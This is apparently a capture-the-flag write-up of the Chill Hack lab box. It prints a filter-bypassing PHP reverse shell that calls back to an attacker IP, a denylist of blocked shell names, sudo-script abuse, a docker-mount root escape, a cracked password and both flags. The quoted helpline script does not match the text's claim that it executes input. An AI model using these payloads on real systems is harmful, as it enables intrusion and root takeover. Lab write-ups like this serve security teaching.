---
title: "Chill Hack"
description: "A command-filtering panel on /secret/ falls to backslash escaping, then a sudo script, steganography, and a writable Docker socket carry the compromise from www-data to root."
difficulty: "Easy"
tags: ["TryHackMe", "VulnHub", "Linux", "Command Injection", "Filter Bypass", "Steganography", "Docker", "Privilege Escalation"]
date: "2026-10-29"
---

## Overview

Chill Hack is a Linux box that looks simple at first glance and then unfolds into a convincing multi-user compromise. Anonymous FTP provides a note naming two users and warning that commands are filtered. A hidden `/secret/` panel turns out to execute server-side commands, but it blocks obvious shell names such as `php`, `sh`, `bash`, `nc`, and `python`. The local `rev-shell` artifact shows the fix: insert backslashes into the command name so the denylist does not match, while the shell still executes the intended binary.

That yields a `www-data` shell. From there, `sudo -l` exposes a script that **apaar** can run with `sudo -u apaar`, and the script executes arbitrary input as that user. The user flag lives in apaar's home. Pivoting again requires reading a hint in the web root, extracting a backup archive from an image with steghide, and recovering anurodh's password from source code. Finally, anurodh belongs to the `docker` group, which is equivalent to root: mounting the host filesystem into a container and chrooting into it gives full control.

![Chill Hack attack chain from FTP hint to Docker root](/assets/screenshots/chillhack/attack-chain.svg)

The local room folder contains the scan, directory enumeration, the hint note, the obfuscated reverse shell, a LinPEAS copy, and both flag files. No local screenshots were provided, so the walkthrough includes clearly credited screenshots from a public writeup plus original diagrams for the two bypasses that are easier to explain visually.

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe / VulnHub |
| Room | Chill Hack |
| Difficulty | Easy |
| Target | `10.49.188.238` at scan time (instance-specific) |
| Open ports | 21/FTP, 22/SSH, 80/HTTP |
| Services | vsftpd 3.0.5, OpenSSH 8.2p1, Apache 2.4.41 |
| FTP | Anonymous login, `note.txt` only |
| Web path | `/secret/` command panel |
| Foothold | Command injection with backslash filter bypass |
| Users | `www-data` → `apaar` → `anurodh` → `root` |
| User flag | `{USER-FLAG: e8vpd3323cfvlp0qpxxx9qtr5iq37oww}` |
| Root flag | `{ROOT-FLAG: w18gfpn9xehsgd3tovhk0hby4gdp89bg}` |

## Enumeration

### Nmap

```bash
nmap -sV -sC -oN nmap.txt -Pn 10.49.188.238
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Game Info
```

Anonymous FTP is enabled again, and the web server title is `Game Info`. The FTP share has a single file.

### FTP Hint

```bash
ftp 10.49.188.238
# Name: anonymous
# ftp> get note.txt
```

```text
Anurodh told me that there is some filtering on strings being put in the command -- Apaar
```

The note gives two usernames—**Anurodh** and **Apaar**—and, more importantly, tells us that the web application filters command strings. That is a direct hint that command injection is expected.

### Web Enumeration

The main page is a game information site. Directory brute force finds a hidden path:

```bash
gobuster dir -u http://10.49.188.238/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

```text
/secret         (Status: 301) [--> http://10.49.188.238/secret/]
/images         (Status: 301)
/files          (Status: 301)
```

`/secret/` presents an input box that accepts a command and returns its output. Testing confirms command injection:

```text
whoami
www-data
```

However, common shell names are blocked. Requests containing `php`, `sh`, `bash`, `nc`, `python`, `cat`, `ls`, `rm`, `head`, `tail`, `more`, and `less` are rejected. Reading the application source later shows a denylist of these strings.

![The /secret/ command panel](/assets/screenshots/chillhack/command-panel.jpg)

## Initial Access — Bypassing the Filter

A denylist is weaker than an allowlist because it only blocks the exact strings it knows. The local `rev-shell` file demonstrates a neat bypass:

```bash
p\h\p -r '$sock=fsockopen("192.168.133.103",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

In a shell, a backslash quotes the character that follows it and is removed before execution. Therefore `p\h\p` is still the command `php`, but the literal string `php` never appears in the input. The filter sees `p\h\p`, does not match its denylist, and forwards the command to the shell, where it becomes a valid PHP reverse shell payload.

![Backslash escaping bypasses the command filter](/assets/screenshots/chillhack/filter-bypass.svg)

Start a listener first, then submit the obfuscated command through the form:

```bash
nc -lvnp 4444
```

The callback arrives:

```text
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Public writeups show equivalent alternatives: using `$IFS` instead of spaces, environment-variable slicing such as `$BASH` substrings, base64-encoded commands, or `find / -name ... -exec` to avoid blocked utilities. The local artifact uses backslash escaping, so that is the technique shown here. The principle is the same in every case: the filter is matching text, not interpreting the command the way the shell does.

![Reverse shell listener catching www-data](/assets/screenshots/chillhack/reverse-shell.jpg)

### Why the exploit works

The application passes user input to a shell without proper validation. Its only defense is a blacklist of literal substrings. Backslash escaping produces a semantically identical command with a different textual representation, so the blacklist is bypassed. The real fix is to avoid invoking a shell at all; if commands are unavoidable, use a strict allowlist and argument arrays.

## Privilege Escalation — www-data to apaar

The first escalation is almost handed over:

```bash
sudo -l
```

```text
User www-data may run the following commands on chillhack:
    (apaar : ALL) NOPASSWD: /home/apaar/.helpline.sh
```

![sudo -l showing the apaar runas script](/assets/screenshots/chillhack/sudo-l.jpg)

`www-data` can run `.helpline.sh` as **apaar** without a password. Reading the script reveals the problem:

```bash
#!/bin/bash
echo "Please enter the email ID to which you want to send the message:"
read email
echo "Please enter your message:"
read msg
echo "$email $msg" | mail -s "Help Line Message" "root@chillhack.thm"
echo "$msg" 2>/dev/null
```

The final line executes the contents of `$msg` as a command. Since `sudo -u apaar` runs the script with apaar's privileges, anything entered at the message prompt runs as apaar.

Run the script and enter a shell as the message:

```bash
sudo -u apaar /home/apaar/.helpline.sh
# email: test@test.com
# message: /bin/sh -i
```

The spawned shell is apaar:

```text
$ id
uid=1001(apaar) gid=1001(apaar) groups=1001(apaar)
$ cat /home/apaar/local.txt
{USER-FLAG: e8vpd3323cfvlp0qpxxx9qtr5iq37oww}
```

Some published walkthroughs use `/usr/bin/script -qc /bin/bash /dev/null` at the prompt instead of `/bin/sh -i`. Both work for the same reason: the script treats the message as executable input.

![The helpline script spawning a shell as apaar](/assets/screenshots/chillhack/helpline.jpg)

### Why the escalation works

A privileged wrapper script should never pass user-controlled input to a shell. Here, `.helpline.sh` is explicitly allowed by `sudo` and then calls `$msg` directly. The sudo policy trusts the script, but the script does not protect its own input, so the trust boundary collapses.

## Privilege Escalation — apaar to anurodh

The local room folder includes `linpeas.sh`, the standard privilege-escalation enumeration script. Run it as apaar:

```bash
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh
```

The interesting trail starts in the web root:

```bash
cat /var/www/files/hacker.php
```

```text
The filename of the image is:hacker-with-laptop_23-2147985341.jpg
```

The phrase "look in the dark" elsewhere in the site points to hidden data in that JPEG. Download the image locally and inspect it with steghide:

```bash
steghide info hacker-with-laptop_23-2147985341.jpg
steghide extract -sf hacker-with-laptop_23-2147985341.jpg
# passphrase: (empty)
```

That produces `backup.zip`. The archive itself is password protected, so extract its hash and crack it against `rockyou.txt`:

```bash
zip2john backup.zip > chill_zip
john -w=/usr/share/wordlists/rockyou.txt chill_zip
# pass1word
```

Unzip the archive with that password:

```bash
unzip -P 'pass1word' backup.zip
# inflating: source_code.php
```

`source_code.php` contains a login check that compares a password against a fixed base64 string:

```php
if (base64_encode($password) == "IWQwbnRLbjB3bVlwQHNzdzByZA==")
```

Base64 is encoding, not encryption, so the plaintext can be recovered immediately:

```bash
base64 -d <<< 'IWQwbnRLbjB3bVlwQHNzdzByZA=='
# !d0ntKn0wmYp@ssw0rd
```

Switch to anurodh with that decoded password:

```bash
su anurodh
# Password: !d0ntKn0wmYp@ssw0rd
id
# uid=1002(anurodh) gid=1002(anurodh) groups=1002(anurodh),999(docker)
```

The important group is `docker`. Membership in the `docker` group effectively grants root because the Docker daemon runs as root and can mount arbitrary host paths into containers.

![The image that hides the backup archive](/assets/screenshots/chillhack/stego-image.jpg)

An alternative route published in several writeups uses MySQL credentials found on the box, a local port forward to a `portal` service on port 9001, and a login that reveals the same password. The steganography path is shorter and does not require a second tunnel.

### Why the pivot works

The credential was split across three layers: a JPEG with an embedded archive, an archive protected by a weak ZIP password, and a source file containing a base64 string. None of these is a vulnerability by itself, but developers should never store credentials in web-accessible source or hide operational files in images. Once the password is recovered, account reuse gives access to the docker group.

## Privilege Escalation — anurodh to root

Because anurodh can talk to the Docker socket, mount the host's root filesystem inside a privileged container and chroot into it:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

The resulting shell sees the host filesystem and runs with root privileges:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/proof.txt
{ROOT-FLAG: w18gfpn9xehsgd3tovhk0hby4gdp89bg}
```

![Root shell via the mounted Docker socket](/assets/screenshots/chillhack/docker-root.jpg)

### Why the escalation works

The Docker socket is not a normal user capability. The daemon creates containers with root-level host access, and mounting `/` into a container gives the container full visibility of the host filesystem. With `chroot /mnt`, commands execute against the host root. This is why adding a user to the `docker` group is generally treated as equivalent to granting root.

## Flags

Both values are present in the local `user.txt` and `root.txt` files and match the current published version of the room. Older VulnHub/THM iterations used different placeholder-style strings, so older writeups may show different values.

| Flag | Path | Value |
|------|------|-------|
| User | `/home/apaar/local.txt` | `{USER-FLAG: e8vpd3323cfvlp0qpxxx9qtr5iq37oww}` |
| Root | `/root/proof.txt` | `{ROOT-FLAG: w18gfpn9xehsgd3tovhk0hby4gdp89bg}` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt -Pn 10.49.188.238` | Enumerate FTP, SSH, HTTP, and anonymous FTP |
| `ftp 10.49.188.238` | Download `note.txt` for usernames and the filtering hint |
| `gobuster dir -u http://10.49.188.238/ -w ...` | Discover `/secret/`, `/images/`, and `/files/` |
| `p\h\p -r '$sock=fsockopen("ATTACKER",4444);exec("/bin/sh -i <&3 >&3 2>&3");'` | Command-filter bypass and reverse shell |
| `nc -lvnp 4444` | Catch the `www-data` shell |
| `sudo -l` | Find `(apaar : ALL) NOPASSWD: /home/apaar/.helpline.sh` |
| `sudo -u apaar /home/apaar/.helpline.sh` | Enter `/bin/sh -i` at the message prompt |
| `cat /home/apaar/local.txt` | Read the user flag |
| `/tmp/linpeas.sh` | Enumerate users, groups, files, and services |
| `steghide extract -sf hacker-with-laptop_23-2147985341.jpg` | Extract `backup.zip` |
| `zip2john backup.zip > chill_zip; john -w=rockyou.txt chill_zip` | Crack the ZIP password (`pass1word`) |
| `unzip -P 'pass1word' backup.zip` | Extract `source_code.php` |
| `base64 -d <<< 'IWQwbnRLbjB3bVlwQHNzdzByZA=='` | Decode anurodh's password |
| `su anurodh` | Switch to the docker-group user |
| `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` | Mount the host root and get a root shell |
| `cat /root/proof.txt` | Read the root flag |

## Lessons Learned

**Denylists are fragile.** Filtering for the literal string `php` does not stop `p\h\p`, `$IFS`, base64, or environment-variable tricks. If a command must be executed, prefer a strict allowlist and avoid passing input through a shell.

**Sudo trust is only as strong as the script.** A script allowed by `sudo -l` can become a privilege-escalation primitive if it interpolates user input into a command. Review every script exposed through sudo, not just the sudoers entry.

**Hidden data is often part of the puzzle.** The steghide archive and base64 password show that CTF boxes may require following hints across images, source files, and databases.

**Docker group membership is root.** Mounting the host filesystem into a container and chrooting bypasses the distinction between container and host. Treat docker-group access as administrative access.

**Multiple pivots are normal.** This box moves through four identities. Each stage exposes a different clue: the FTP note, the sudo policy, the web root source, and the group membership.

## References

- [TryHackMe — Chill Hack](https://tryhackme.com/room/chillhack)
- [HackPaper — TryHackMe Chill Hack writeup](https://hackpaper.com/2025/tryhackme-chillhack-writeup) — screenshots used in this post
- [crazyeights225 — TryHackMe: ChillHack](https://crazyeights225.github.io/chillhack/)
- [syselement — Chill Hack](https://blog.syselement.com/home/cyber-everything/writeups-walkthroughs/tryhackme/practice/easy/chillhack)
- [CyberFarhan — Chill Hack TryHackMe](https://dev.to/cyberfarhan/a-writable-docker-socket-is-just-root-with-extra-steps-chill-hack-tryhackme-2ich)
- [tonyrahmos — Chill Hack TryHackMe WriteUp](https://tonyrahmos.medium.com/chill-hack-tryhackme-writeup-d915fda173b3)
- [Pentestmonkey — PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
- [Steghide](https://steghide.sourceforge.net/)
- [GTFOBins — docker](https://gtfobins.github.io/gtfobins/docker/)
